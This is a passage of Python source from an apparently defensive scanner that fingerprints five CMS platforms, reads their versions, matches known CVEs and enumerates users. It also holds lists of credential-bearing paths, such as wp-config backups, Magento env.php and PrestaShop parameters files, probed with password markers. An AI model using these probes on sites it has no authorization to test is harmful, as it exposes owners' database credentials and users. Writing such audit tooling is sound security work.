        (3, "body", r'/core/(?:misc|modules|themes)/', "Drupal core path"),
        (2, "body", r'Drupal\.settings|drupal-settings-json', "Drupal JS settings"),
        (1, "body", r'<body[^>]+class=["\'][^"\']*\bpath-node\b', "Drupal body class"),
    ],
    "prestashop": [
        (3, "body", r'/modules/ps_[a-z]{4,}/', "ps_* native module path"),
        (3, "header", r'set-cookie:[^\n]*PrestaShop-', "PrestaShop session cookie"),
        (3, "body", r'(?:window|var)\s*\.?\s*prestashop\s*=', "prestashop JS global"),
        (2, "body", r'/themes/_core/js/', "PrestaShop core theme assets"),
        (2, "body", r'/modules/blockcart/', "blockcart module (1.6)"),
        (1, "body", r'/img/p/\d', "PrestaShop product image path"),
    ],
    "magento": [
        (3, "body", r'/static/(?:version\d{6,}/)?frontend/[A-Z][\w]+/[\w-]+/', "Magento 2 static theme path"),
        (3, "body", r'data-mage-init=|"Magento_[A-Z]\w+/js/', "Magento 2 RequireJS module"),
        (3, "header", r'set-cookie:[^\n]*\b(?:mage-cache-sessid|mage-cache-storage)', "Magento cache cookie"),
        (2, "body", r'Mage\.Cookies|/skin/frontend/', "Magento 1 markup"),
        (2, "header", r'x-magento-(?:cache|tags|vary)', "X-Magento header"),
    ],
}

# When the homepage alone says nothing (a static landing page, a splash), the
# CMS's own login page usually still answers. Each entry is (path, markers that
# must ALL be present, label). Only checked when the homepage scored below 3.
_CMS_LOGIN_FALLBACKS = {
    "wordpress": ("/wp-login.php", (b"wp-submit", b"user_login"), "wp-login.php form"),
    "joomla": ("/administrator/", (b"com_login", b"task"), "Joomla administrator login"),
    "drupal": ("/user/login", (b"user-login-form", b"form_id"), "Drupal user login form"),
    "magento": ("/customer/account/login/", (b"form-key", b"login[username]"), "Magento customer login"),
}

# Where each CMS states its version, and how to read it. Every source except
# the already-fetched homepage passes the catch-all and soft-404 checks, and
# must also carry the product token, so a catch-all page saying "Version 2.1"
# cannot become the WordPress version.
_CMS_VERSION_SOURCES = {
    "wordpress": [
        ("/", r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']\s*WordPress\s+([\d.]+)'),
        # core assets carry the core version; jquery and plugin assets do not
        ("/", r'/wp-includes/(?:js/wp-emoji-release|css/dist/block-library/style|css/dashicons)'
              r'[^"\'\s]*\?ver=(\d+\.\d+(?:\.\d+)?)'),
        ("/feed/", r'<generator>https?://wordpress\.org/\?v=([\d.]+)'),
    ],
    "joomla": [
        ("/administrator/manifests/files/joomla.xml", r'<version>\s*([\d.]+)\s*</version>'),
        ("/language/en-GB/en-GB.xml", r'<version>\s*([\d.]+)\s*</version>'),
        ("/", r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']\s*Joomla[^"\']*?([\d.]+)'),
    ],
    "drupal": [
        # Drupal 8+ stamps core library assets with ?v=<core version>
        ("/", r'/core/(?:misc|assets/vendor/[\w.-]+|modules/[\w]+/js)/[^"\'\s?]+\?v=(\d+\.\d+\.\d+)'),
        ("/CHANGELOG.txt", r'Drupal\s+([\d.]+),'),
        ("/core/CHANGELOG.txt", r'Drupal\s+([\d.]+),'),
        ("/", r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']\s*Drupal\s+([\d.]+)'),
    ],
    "prestashop": [
        ("/docs/CHANGELOG.txt", r'(?:^|\n)\s*v?([\d]+\.[\d]+\.[\d]+(?:\.[\d]+)?)'),
    ],
    "magento": [
        # Magento 2 answers this with "Magento/2.4 (Community)"
        ("/magento_version", r'^Magento/(\d+\.\d+)'),
    ],
}

# Token a version source must contain to count (catch-all pages rarely do).
_CMS_VERSION_TOKEN = {
    "/feed/": b"wordpress.org",
    "/administrator/manifests/files/joomla.xml": b"<extension",
    "/language/en-GB/en-GB.xml": b"<metafile",
    "/CHANGELOG.txt": b"Drupal",
    "/core/CHANGELOG.txt": b"Drupal",
    "/docs/CHANGELOG.txt": b"PrestaShop",
    "/magento_version": b"Magento/",
}

# CMS-specific paths worth probing once the CMS is known.
#   kind "file": counts only on 200, with its markers if it has any, and never
#                as rendered HTML. A 401/403 on a file proves nothing: WAFs and
#                htaccess rules block *.bak, ~ and .swp whether or not the file
#                exists, so a 403 there was reported as a high finding on stock
#                installs.
#   kind "dir":  a listing has to actually be a listing.
#   kind "page": an HTML page; 401/403 is kept, at info, as "exists but blocked".
_CMS_PATHS = {
    "wordpress": [
        ("/wp-config.php.bak", "wp-config backup", "critical", "file"),
        ("/wp-config.php~", "wp-config backup (~)", "critical", "file"),
        ("/wp-config.php.save", "wp-config backup (.save)", "critical", "file"),
        ("/wp-config.php.old", "wp-config backup (.old)", "critical", "file"),
        ("/.wp-config.php.swp", "wp-config vim swap", "critical", "file"),
        ("/wp-content/debug.log", "WordPress debug log", "high", "file"),
        ("/wp-content/backup-db/", "database backup directory listing", "critical", "dir"),
        ("/wp-content/uploads/", "uploads directory listing", "medium", "dir"),
        ("/wp-content/plugins/", "plugins directory listing", "medium", "dir"),
        ("/wp-admin/install.php", "installer reachable", "critical", "page"),
        ("/wp-admin/setup-config.php", "setup wizard reachable", "critical", "page"),
        ("/wp-admin/maint/repair.php", "database repair page enabled", "high", "page"),
        ("/wp-cli.yml", "WP-CLI config", "medium", "file"),
    ],
    "joomla": [
        ("/configuration.php.bak", "Joomla configuration backup", "critical", "file"),
        ("/configuration.php~", "Joomla configuration backup (~)", "critical", "file"),
        ("/configuration.php.old", "Joomla configuration backup (.old)", "critical", "file"),
        ("/administrator/logs/error.php", "administrator error log", "high", "file"),
        ("/logs/error.php", "error log", "high", "file"),
        ("/installation/", "installer still present", "critical", "page"),
        ("/administrator/", "administrator login reachable", "info", "page"),
    ],
    "drupal": [
        ("/sites/default/settings.php.bak", "settings.php backup", "critical", "file"),
        ("/sites/default/settings.php~", "settings.php backup (~)", "critical", "file"),
        ("/sites/default/files/.ht.sqlite", "SQLite database", "critical", "file"),
        ("/core/install.php", "installer reachable", "critical", "page"),
        ("/install.php", "installer reachable", "critical", "page"),
        ("/update.php", "update script reachable without login", "high", "page"),
        ("/sites/default/files/", "files directory listing", "medium", "dir"),
        ("/user/register", "open self-registration", "low", "page"),
    ],
    "prestashop": [
        # 1.7 and later keep database credentials here; 1.6 used config/
        ("/app/config/parameters.php",     "parameters.php (database credentials)", "critical", "file"),
        ("/app/config/parameters.yml",     "parameters.yml (database credentials)", "critical", "file"),
        ("/config/settings.inc.php.bak",   "settings.inc.php backup",               "critical", "file"),
        ("/config/settings.old.php",       "old settings file",                     "critical", "file"),
        ("/install/",                      "installer still present",               "critical", "page"),
        ("/admin/",                        "default admin directory not renamed",   "high", "page"),
        ("/var/logs/",                     "application log directory listing",     "high", "dir"),
        ("/modules/",                      "modules directory listing",             "medium", "dir"),
        ("/docs/CHANGELOG.txt",            "version changelog",                     "low", "file"),
    ],
    "magento": [
        ("/app/etc/env.php",               "env.php (database credentials, crypt key)", "critical", "file"),
        ("/app/etc/local.xml",             "local.xml (Magento 1 credentials)",     "critical", "file"),
        ("/app/etc/env.php.bak",           "env.php backup",                        "critical", "file"),
        ("/var/log/system.log",            "system log",                            "high", "file"),
        ("/var/log/exception.log",         "exception log",                         "high", "file"),
        ("/var/export/",                   "export directory listing",              "high", "dir"),
        ("/var/backups/",                  "backups directory listing",             "critical", "dir"),
        ("/downloader/",                   "Magento Connect Manager (Magento 1)",   "high", "page"),
        ("/admin",                         "default admin path not changed",        "medium", "page"),
    ],
}

# Proof that a feature is NOT exposed, even though the path answers 200.
#
# This exists because a real WordPress answers 200 on /wp-admin/install.php
# with "You appear to have already installed WordPress", and 200 on
# maint/repair.php with "please add the following line to your wp-config" --
# meaning repair is switched off. Both read as reachable installers to a check
# that only looks at the status code.
_CMS_PATH_ANTI_MARKERS = {
    "/wp-admin/install.php": [
        b"already installed", b"Already Installed",
        b"clear your old database tables",
    ],
    "/wp-admin/setup-config.php": [
        b"already", b"delete it first",
    ],
    "/wp-admin/maint/repair.php": [
        b"WP_ALLOW_REPAIR", b"allow use of this page",
        b"please add the following line",
    ],
    "/core/install.php": [b"already installed", b"Drupal already installed"],
    "/install.php": [b"already installed"],
    "/update.php": [b"access denied", b"Access denied", b"update.php?op=login",
                    b"user-login-form"],
    "/installation/": [b"already installed", b"Joomla! is already installed"],
    "/install/": [b"already installed", b"PrestaShop is already installed",
                  b"delete the install"],
    "/user/register": [b"Access denied", b"only administrators"],
}

# Positive proof. A plain list = any one marker is enough. A tuple inside the
# list = all of its markers must be present.
_CMS_PATH_MARKERS = {
    "/wp-config.php.bak": [b"DB_NAME", b"DB_PASSWORD"],
    "/wp-config.php~": [b"DB_NAME", b"DB_PASSWORD"],
    "/wp-config.php.save": [b"DB_NAME", b"DB_PASSWORD"],
    "/wp-config.php.old": [b"DB_NAME", b"DB_PASSWORD"],
    # a vim swap file starts with b0VIM; the config words alone could be prose
    "/.wp-config.php.swp": [(b"b0VIM", b"DB_NAME"), (b"b0VIM", b"DB_PASSWORD")],
    "/wp-content/debug.log": [b"PHP Warning", b"PHP Notice", b"PHP Fatal", b"PHP Deprecated",
                              b"Stack trace"],
    "/wp-admin/install.php": [(b"WordPress", b"weblog_title")],
    "/wp-admin/setup-config.php": [(b"wp-config", b"dbname")],
    "/wp-admin/maint/repair.php": [(b"repair", b"WordPress")],
    "/wp-cli.yml": [b"path:", b"url:", b"user:"],
    "/configuration.php.bak": [(b"JConfig", b"public $")],
    "/configuration.php~": [(b"JConfig", b"public $")],
    "/configuration.php.old": [(b"JConfig", b"public $")],
    "/administrator/logs/error.php": [b"#Fields:", b"#Software: Joomla"],
    "/logs/error.php": [b"#Fields:", b"#Software: Joomla"],
    "/installation/": [(b"Joomla", b"install")],
    "/administrator/": [b"com_login", b"mod-login-username"],
    "/sites/default/settings.php.bak": [(b"$databases", b"<?php")],
    "/sites/default/settings.php~": [(b"$databases", b"<?php")],
    "/sites/default/files/.ht.sqlite": [b"SQLite format 3"],
    "/core/install.php": [(b"Drupal", b"install")],
    "/install.php": [(b"Drupal", b"install")],
    "/update.php": [(b"Drupal", b"update")],
    "/user/register": [b"user-register-form"],
    "/app/config/parameters.php":   [b"database_password", b"database_user"],
    "/app/config/parameters.yml":   [b"database_password", b"database_user"],
    "/config/settings.inc.php.bak": [b"_DB_PASSWD_", b"_DB_NAME_"],
    "/config/settings.old.php":     [b"_DB_PASSWD_", b"_DB_NAME_"],
    "/install/":                    [(b"PrestaShop", b"install")],
    "/admin/":                      [(b"PrestaShop", b"passwd"), (b"PrestaShop", b"AdminLogin")],
    "/docs/CHANGELOG.txt":          [b"PrestaShop"],
    "/app/etc/env.php":             [(b"'crypt'", b"'db'"), (b"'crypt'", b"'key'")],
    "/app/etc/local.xml":           [(b"<config", b"<crypt>")],
    "/app/etc/env.php.bak":         [(b"'crypt'", b"'db'")],
    "/var/log/system.log":          [b"main.ERROR", b"main.CRITICAL", b"main.INFO", b"ERR (3)"],
    "/var/log/exception.log":       [b"main.CRITICAL", b"Exception"],
    "/downloader/":                 [b"Magento Connect", b"Magento Downloader"],
    "/admin":                       [(b"Magento", b"login[username]"), (b"Magento", b"form_key")],
}

_DIRLIST_MARKERS = (b"Index of /", b"<title>Index of", b"Parent Directory",
                    b"[To Parent Directory]")


def _markers_ok(content, markers):
    """True if any marker (or any all-of tuple of markers) is in content."""
    for m in markers:
        if isinstance(m, tuple):
            if all(x in content for x in m):
                return True
        elif m in content:
            return True
    return False


def _cms_detect(domain, home=None, base_sigs=None):
    """
    Identify the CMS, scoring weighted signals from the homepage.

    `home` is an already-fetched homepage response, so detection, platform
    fingerprinting, version reading and WordPress enumeration share one
    request. When the homepage scores below 3 (a static landing page, a
    splash), each CMS's own login page is tried as a fallback.

    Returns {cms, confidence, score, signals, candidates}. A score below 3 is
    reported as unidentified rather than guessed at: a wrong CMS sends the
    whole module down the wrong path.
    """
    out = {"cms": None, "confidence": "none", "score": 0, "signals": [],
           "candidates": {}, "error": None}
    r = home if home is not None else _cms_get(domain, "/")
    if r is None:
        out["error"] = "homepage unreachable"
        return out
    try:
        body = r.text or ""
    except Exception:
        body = ""
    headers = "\n".join(f"{k}: {v}" for k, v in r.headers.items()).lower()

    scores, hits = {}, {}
    for cms, sigs in _CMS_SIGNALS.items():
        total, found = 0, []
        for weight, where, pattern, label in sigs:
            hay = headers if where == "header" else body
            if re.search(pattern, hay, re.I):
                total += weight
                found.append(f"{label} ({where})")
        if total:
            scores[cms] = total
            hits[cms] = found

    if not scores or max(scores.values()) < 3:
        def _try(item):
            cms, (path, need, label) = item
            rr = _cms_get(domain, path, timeout=7)
            if rr is None or rr.status_code != 200:
                return None
            if base_sigs and _is_catchall(rr, base_sigs, path):
                return None
            content = rr.content or b""
            if all(n in content for n in need):
                return cms, label
            return None
        with concurrent.futures.ThreadPoolExecutor(max_workers=4) as ex:
            for res in ex.map(_try, _CMS_LOGIN_FALLBACKS.items()):
                if res:
                    cms, label = res
                    scores[cms] = scores.get(cms, 0) + 3
                    hits.setdefault(cms, []).append(f"{label} (fallback)")

    out["candidates"] = scores
    if not scores:
        return out
    best = max(scores, key=lambda k: scores[k])
    out["score"] = scores[best]
    out["signals"] = hits[best]
    if scores[best] >= 3:
        out["cms"] = best
        out["confidence"] = "high" if scores[best] >= 5 else "medium"
    return out


def _cms_version(domain, cms, home=None, base_sigs=None):
    """Read the CMS version from wherever it states it."""
    home_text = None
    if home is not None:
        try:
            home_text = home.text or ""
        except Exception:
            home_text = ""
    for path, pattern in _CMS_VERSION_SOURCES.get(cms, []):
        if path == "/" and home_text is not None:
            txt = home_text
        else:
            r = _cms_get(domain, path, timeout=7)
            if r is None or r.status_code != 200:
                continue
            if path != "/":
                if base_sigs and _is_catchall(r, base_sigs, path):
                    continue
                if _looks_soft_404(r):
                    continue
                token = _CMS_VERSION_TOKEN.get(path)
                if token and token not in (r.content or b""):
                    continue
            try:
                txt = r.text or ""
            except Exception:
                continue
        m = re.search(pattern, txt, re.I | re.M)
        if m:
            return {"version": m.group(1).rstrip("."), "source": path}
    return {"version": None, "source": None}


# ── latest release, from the vendor's own public API (no contact with the target)
_CMS_LATEST_CACHE = {}


def _cms_latest(cms):
    """Latest stable release of a CMS, or None. Cached for the process."""
    if cms in _CMS_LATEST_CACHE:
        return _CMS_LATEST_CACHE[cms]
    latest = None
    try:
        if cms == "wordpress":
            r = req("https://api.wordpress.org/core/version-check/1.7/", timeout=8)
            if r is not None and r.status_code == 200:
                offers = (r.json() or {}).get("offers") or []
                if offers:
                    latest = offers[0].get("current") or offers[0].get("version")
        elif cms == "drupal":
            r = req("https://updates.drupal.org/release-history/drupal/current", timeout=8)
            if r is not None and r.status_code == 200:
                m = re.search(r'<release>.*?<version>(\d+\.\d+\.\d+)</version>', r.text, re.S)
                latest = m.group(1) if m else None
    except Exception:
        latest = None
    _CMS_LATEST_CACHE[cms] = latest
    return latest


def _outdated_finding(cms, version, latest):
    """A finding when the core is behind the latest release, else None."""
    if not version or not latest or _vcmp(version, latest) is None:
        return None
    if _vcmp(version, latest) >= 0:
        return None
    pv, pl = _vparse(version), _vparse(latest)
    major_gap = pl[0] - pv[0]
    minor_gap = (pl[1] - pv[1]) if major_gap == 0 else None
    behind = (f"{major_gap} major release(s)" if major_gap
              else f"{minor_gap} minor release(s)" if minor_gap
              else "patch release(s)")
    sev = "medium" if major_gap or (minor_gap or 0) >= 2 else "low"
    return {
        "name": f"{_cms_name(cms)} core is outdated",
        "severity": sev, "path": "",
        "detail": f"{_cms_name(cms)} {version} is {behind} behind {latest}.",
        "confidence": "version-inference",
    }


# ── Joomla CVE-2023-23752 (CISA KEV): improper access check in the web API ──
# Detection only: the version is read from the manifest, and the presence of
# the API is checked with a request that does NOT use the bypass parameter.
def _joomla_kev_checks(domain, version, findings):
    if not version or _vcmp(version, "4.0.0") is None:
        return
    if _vcmp(version, "4.0.0") >= 0 and _vcmp(version, "4.2.7") <= 0:
        r = _cms_get(domain, "/api/index.php/v1/config/application", timeout=7,
                     allow_redirects=False)
        api = bool(r is not None and r.status_code in (401, 403)
                   and "json" in (r.headers.get("Content-Type") or "").lower())
        findings.append({
            "name": "Joomla web API improper access check (CVE-2023-23752)",
            "severity": "high", "path": "/api/index.php/v1/config/application",
            "detail": (f"Joomla {version} is in the affected range 4.0.0 to 4.2.7. "
                       + ("The web API answers and asks for credentials, so the "
                          "endpoint the bypass targets is reachable. "
                          if api else "")
                       + "Fixed in 4.2.8. Listed in CISA KEV."),
            "cve": "CVE-2023-23752",
            "confidence": "version-inference",
        })


def _wordpress_kev_checks(version, findings):
    """
    wp2shell (July 2026, CISA KEV): CVE-2026-63030 (REST batch-route confusion,
    introduced in 6.9) chained with CVE-2026-60137 (WP_Query author__not_in SQL
    injection) gives unauthenticated RCE on 6.9.0-6.9.4 and 7.0.0-7.0.1; 6.8.0-
    6.8.5 has the SQL injection alone. Fixed in 6.8.6, 6.9.5 and 7.0.2.
    Version comparison only.
    """
    if not version or _vcmp(version, "6.8.0") is None:
        return
    v = version

    def between(lo, hi_excl):
        return _vcmp(v, lo) >= 0 and _vcmp(v, hi_excl) < 0
    if between("6.9.0", "6.9.5") or between("7.0.0", "7.0.2"):
        findings.append({
            "name": "wp2shell: WordPress core pre-auth RCE chain (CVE-2026-63030 + CVE-2026-60137)",
            "severity": "critical", "path": "/wp-json/batch/v1", "cve": "CVE-2026-63030",
            "detail": (f"WordPress {v} is in the affected range (6.9.0-6.9.4, 7.0.0-7.0.1). The REST "
                       f"batch-route confusion plus the author__not_in SQL injection give "
                       f"unauthenticated code execution; both are on CISA KEV with public exploits. "
                       f"Fixed in 6.9.5 and 7.0.2 (forced auto-update)."),
            "confidence": "version-inference",
        })
    elif between("6.8.0", "6.8.6"):
        findings.append({
            "name": "WordPress core SQL injection (CVE-2026-60137)",
            "severity": "high", "path": "/", "cve": "CVE-2026-60137",
            "detail": (f"WordPress {v} is in 6.8.0-6.8.5: the WP_Query author__not_in SQL injection "
                       f"from the wp2shell disclosure (CISA KEV). The RCE chain needs 6.9+. Fixed in 6.8.6."),
            "confidence": "version-inference",
        })


def _xmlrpc_check(domain, base_sigs, findings):
    """
    Is WordPress XML-RPC on, and which of its risky methods does it expose?

    WordPress has answered GET on xmlrpc.php with HTTP 405 and "XML-RPC server
    accepts POST requests only" since 4.2, so a status filter of 200/401/403
    could never see it. Presence is read from that answer; the method list
    comes from system.listMethods, the endpoint's own self-description.
    """
    r = _cms_get(domain, "/xmlrpc.php", timeout=7, allow_redirects=False)
    if r is None:
        return
    if b"XML-RPC server accepts POST requests only" not in (r.content or b""):
        return
    body = ('<?xml version="1.0"?><methodCall><methodName>system.listMethods'
            '</methodName><params></params></methodCall>')
    rp = _cms_get(domain, "/xmlrpc.php", method="POST", data=body, timeout=8,
                  allow_redirects=False, headers={"Content-Type": "text/xml"})
    methods = []
    if rp is not None and rp.status_code == 200 and b"<methodResponse" in (rp.content or b""):
        methods = re.findall(r'<string>([\w.]+)</string>', rp.text or "")
    risky = [m for m in ("system.multicall", "pingback.ping", "wp.getUsersBlogs")
             if m in methods]
    sev = "medium" if ("system.multicall" in risky or "pingback.ping" in risky) else "low"
    detail = "XML-RPC is enabled."
    if methods:
        detail += f" {len(methods)} methods exposed"
        if risky:
            detail += (": " + ", ".join(risky)
                       + " (multicall lets one request try hundreds of passwords; "
                         "pingback can be abused to make the site send requests).")
        else:
            detail += "."
    findings.append({
        "name": "WordPress: XML-RPC enabled", "severity": sev,
        "path": "/xmlrpc.php", "status": r.status_code,
        "size": len(r.content or b""), "url": r.url,
        "detail": detail, "methods": methods[:80], "confidence": "confirmed",
    })


def _prestashop_robots_admin(domain, findings):
    """robots.txt naming a renamed admin directory (only then is it a finding)."""
    r = _cms_get(domain, "/robots.txt", timeout=7, allow_redirects=False)
    if r is None or r.status_code != 200 or _looks_like_html(r.content or b""):
        return
    m = re.search(r'(?im)^\s*Disallow:\s*/((?:admin[a-z0-9_-]{3,})|(?:[a-z0-9_-]{3,}admin[a-z0-9_-]*))/',
                  r.text or "")
    if m:
        findings.append({
            "name": "PrestaShop: robots.txt reveals the admin directory",
            "severity": "low", "path": "/robots.txt", "status": 200,
            "size": len(r.content or b""), "url": r.url,
            "detail": f"Disallow line names /{m.group(1)}/, which looks like the renamed back office.",
            "confidence": "confirmed",
        })


def _cms_enumerate_wordpress(domain, findings, home=None):
    """Users, plugins and themes, from what WordPress already publishes."""
    out = {"users": [], "plugins": [], "themes": [], "user_source": None}

    def _users_from(path):
        r = _cms_get(domain, path)
        if r is None or r.status_code != 200 or "json" not in (r.headers.get("Content-Type") or "").lower():
            return []
        try:
            data = r.json()
        except Exception:
            return []
        users = []
        for u in (data if isinstance(data, list) else [])[:50]:
            if isinstance(u, dict) and (u.get("slug") or u.get("name")):
                users.append({"id": u.get("id"), "name": str(u.get("name", ""))[:60],
                              "slug": str(u.get("slug", ""))[:60]})
        return users

    # The REST API is WordPress's own public endpoint; ?rest_route= reaches it
    # on sites without pretty permalinks.
    for path in ("/wp-json/wp/v2/users", "/?rest_route=/wp/v2/users"):
        out["users"] = _users_from(path)
        if out["users"]:
            out["user_source"] = path
            break

    # ?author=N redirects to /author/<slug>/ when the REST route is closed.
    if not out["users"]:
        for n in (1, 2, 3):
            r = _cms_get(domain, f"/?author={n}", timeout=6, allow_redirects=False)
            loc = (r.headers.get("Location") or "") if r is not None else ""
            m = re.search(r'/author/([a-z0-9_.\-]{1,60})/?', loc, re.I)
            if r is not None and r.status_code in (301, 302) and m:
                out["users"].append({"id": n, "name": "", "slug": m.group(1)})
        if out["users"]:
            out["user_source"] = "/?author=N"

    if out["users"]:
        findings.append({
            "name": "WordPress user enumeration",
            "severity": "medium", "path": out["user_source"],
            "detail": f"{len(out['users'])} username(s) exposed via {out['user_source']}: "
                      + ", ".join(u["slug"] for u in out["users"][:6]),
            "confidence": "confirmed",
        })

    # Plugins and themes, read out of the homepage rather than guessed.
    if home is None:
        home = _cms_get(domain, "/")
    body = (home.text if home is not None else "") or ""
    for kind, pat in (("plugins", r'/wp-content/plugins/([a-z0-9_\-]{2,60})/'),
                      ("themes", r'/wp-content/themes/([a-z0-9_\-]{2,60})/')):
        names = sorted({m.group(1).lower() for m in re.finditer(pat, body, re.I)})
        out[kind] = [{"name": n, "version": None} for n in names[:40]]

    # Version each one from its own readme, which is where WordPress keeps it.
    def _ver(item, kind):
        files = ("readme.txt", "README.txt") if kind == "plugins" else ("style.css",)
        for fn in files:
            rr = _cms_get(domain, f"/wp-content/{kind}/{item['name']}/{fn}", timeout=6)
            if rr is None or rr.status_code != 200 or _looks_like_html(rr.content or b""):
                continue
            t = rr.text or ""
            pat = r'(?im)^\s*Stable tag:\s*([\d.]+)' if kind == "plugins" else r'(?im)^\s*Version:\s*([\d.]+)'
            m = re.search(pat, t)
            if m:
                item["version"] = m.group(1)
                return item
        return item

    todo = [(i, k) for k in ("plugins", "themes") for i in out[k]]
    if todo:
        with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
            list(ex.map(lambda a: _ver(a[0], a[1]), todo))
    return out


def _drupal_jsonapi_users(domain, findings):
    """Drupal JSON:API user listing, when anonymous access is allowed."""
    r = _cms_get(domain, "/jsonapi/user/user", timeout=7, allow_redirects=False)
    if r is None or r.status_code != 200:
        return []
    if "json" not in (r.headers.get("Content-Type") or "").lower():
        return []
    try:
        data = (r.json() or {}).get("data") or []
    except Exception:
        return []
    users = []
    for u in data[:50]:
        attrs = (u or {}).get("attributes") or {}
        name = attrs.get("display_name") or attrs.get("name")
        if name:
            users.append({"id": u.get("id"), "name": str(name)[:60], "slug": str(attrs.get("name") or "")[:60]})
    if users:
        findings.append({
            "name": "Drupal user enumeration via JSON:API",
            "severity": "medium", "path": "/jsonapi/user/user",
            "detail": f"{len(users)} user(s) listed anonymously: "
                      + ", ".join(u["name"] for u in users[:6]),
            "confidence": "confirmed",
        })
    return users


# ── WordPress plugin and theme CVEs, from Wordfence Intelligence (v3) ──
# Versions 1 and 2 of the feed were switched off on 9 March 2026; v3 needs a
# free API key from a wordfence.com account. The feed is cached on disk for a
# day because it is large and the same for every scan.
_WF_FEED_URL = "https://www.wordfence.com/api/intelligence/v3/vulnerabilities/scanner"


def _wordfence_feed():
    key = os.environ.get("WORDFENCE_API_KEY", "").strip()
    if not key or not HAS_REQUESTS:
        return None
    import time as _t
    cache_dir = os.path.join(os.path.expanduser("~"), ".kumo", "cache")
    path = os.path.join(cache_dir, "wordfence-scanner.json")
    try:
        if os.path.exists(path) and _t.time() - os.path.getmtime(path) < 86400:
            with open(path) as fh:
                return json.load(fh)
    except Exception:
        pass
    try:
        r = requests.get(_WF_FEED_URL, headers={"Authorization": f"Bearer {key}"}, timeout=60)
        if r.status_code != 200:
            return None
        data = r.json()
        os.makedirs(cache_dir, exist_ok=True)
        with open(path, "w") as fh:
            json.dump(data, fh)
        return data
    except Exception:
        return None


def _wf_affected(version, ranges):
    """True if version falls in any Wordfence affected_versions range."""
    for rng in (ranges or {}).values():
        lo, hi = rng.get("from_version", "*"), rng.get("to_version", "*")
        if lo not in ("*", "", None):
            c = _vcmp(version, lo)
            if c is None or c < 0 or (c == 0 and not rng.get("from_inclusive", True)):
                continue
        if hi not in ("*", "", None):
            c = _vcmp(version, hi)
            if c is None or c > 0 or (c == 0 and not rng.get("to_inclusive", True)):
                continue
        return True
    return False


def _wp_component_vulns(components, feed):
    """Match (kind, slug, version) components against the Wordfence feed."""
    if not feed or not components:
        return []
    want = {(k, s): v for k, s, v in components if v}
    out = []
    records = feed.values() if isinstance(feed, dict) else feed
    for rec in records:
        if not isinstance(rec, dict):
            continue
        for sw in rec.get("software") or []:
            key = (sw.get("type"), sw.get("slug"))
            v = want.get(key)
            if v and _wf_affected(v, sw.get("affected_versions")):
                cvss = (rec.get("cvss") or {})
                score = cvss.get("score")
                sev = ("critical" if (score or 0) >= 9 else "high" if (score or 0) >= 7
                       else "medium" if (score or 0) >= 4 else "low")
                out.append({
                    "name": f"WordPress {sw.get('type')} {sw.get('slug')} {v}: {rec.get('title', 'known vulnerability')}"[:180],
                    "severity": sev, "path": f"/wp-content/{sw.get('type')}s/{sw.get('slug')}/",
                    "detail": (f"Affected version {v}. "
                               + (f"Patched in {', '.join(sw.get('patched_versions') or [])}. "
                                  if sw.get("patched_versions") else "No patch listed. ")
                               + "Source: Wordfence Intelligence."),
                    "cve": rec.get("cve"), "cvss": score,
                    "confidence": "version-inference",
                })
    return out


def _cms_probe_paths(domain, cms, base_sigs, brand, findings):
    """Probe the CMS's own sensitive paths, with the usual suppression."""

    def one(item):
        path, label, sev, kind = item
        r = _cms_get(domain, path, timeout=7, allow_redirects=False)
        if r is None:
            return None
        if base_sigs and _is_catchall(r, base_sigs, path):
            return None
        if _looks_soft_404(r):
            return None
        status = r.status_code
        content = r.content or b""

        if kind == "file":
            # a file exists only if it is served: 401/403 on *.bak or ~ is the
            # WAF or htaccess talking, not proof the file is there
            if status != 200 or not content:
                return None
            markers = _CMS_PATH_MARKERS.get(path)
            if markers and not _markers_ok(content, markers):
                return None
            if _looks_like_html(content) and not path.endswith(".php"):
                return None
            if path.endswith((".bak", "~", ".old", ".save", ".swp")) and _looks_like_html(content):
                return None
        elif kind == "dir":
            if status != 200 or not any(m in content for m in _DIRLIST_MARKERS):
                return None
            markers = _CMS_PATH_MARKERS.get(path)
            if markers and not _markers_ok(content, markers):
                return None
        else:  # page
            if status not in (200, 401, 403):
                return None
            if status == 200:
                anti = _CMS_PATH_ANTI_MARKERS.get(path)
                if anti and any(m in content for m in anti):
                    return None
                markers = _CMS_PATH_MARKERS.get(path)
                if markers and not _markers_ok(content, markers):
                    return None
                # the site's own templated page answering for this path
                if brand and not markers and _is_site_own_page(r, brand):
                    return None
            else:
                # a blocked page says it exists, nothing more
                sev = "info"

        return {
            "name": f"{_cms_name(cms)}: {label}",
            "severity": sev, "path": path,
            "status": status, "size": len(content),
            "url": r.url,
            "detail": label + (" [exists, access blocked]" if status in (401, 403) else ""),
            "confidence": "confirmed",
        }

    items = _CMS_PATHS.get(cms, [])
    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
        for res in ex.map(one, items):
            if res:
                findings.append(res)
    return len(items)


def scan_cms(domain):
    """
    CMS-aware deep scan.

    Identifies WordPress, Joomla, Drupal, PrestaShop or Magento, then runs only
    that CMS's checks: version (and how far behind the latest release it is),
    its own sensitive paths, and what it publishes about itself. Nothing
    CMS-specific runs unless detection is confident, so a Drupal site is never
    probed for WordPress paths.
    """
    if not HAS_REQUESTS:
        return {"error": "requests required"}

    # One homepage fetch and one catch-all baseline, shared by every step.
    home = _cms_get(domain, "/")
    base_sigs = _catchall_baseline(domain)

    det = _cms_detect(domain, home=home, base_sigs=base_sigs)
    result = {
        "cms": det["cms"], "confidence": det["confidence"],
        "detection_score": det["score"], "signals": det["signals"],
        "candidates": det["candidates"], "version": None, "version_source": None,
        "latest_version": None,
        "findings": [], "users": [], "plugins": [], "themes": [],
        "paths_probed": 0, "severity_counts": {},
        "platforms": [], "not_deep_scanned": [], "addons": [],
    }
    if det.get("error"):
        result["error"] = det["error"]
        return result

    if home is not None:
        try:
            result["platforms"] = _platform_fingerprint(
                home.text[:100000], dict(home.headers),
                {c.name: c.value for c in home.cookies})
        except Exception:
            pass

    result["addons"] = [p for p in result["platforms"] if p in _WW_ECOM_SIGS]
    result["not_deep_scanned"] = [p for p in result["platforms"]
                                  if p not in _CMS_DEEP_SCANNED
                                  and p not in _WW_ECOM_SIGS]
    deep_list = ", ".join(sorted(_CMS_DEEP_SCANNED))

    if not det["cms"]:
        if result["not_deep_scanned"]:
            names = ", ".join(result["not_deep_scanned"])
            result["note"] = (
                f"{names} identified, but Kumo has no deep checks for "
                f"{'it' if len(result['not_deep_scanned']) == 1 else 'them'} yet. "
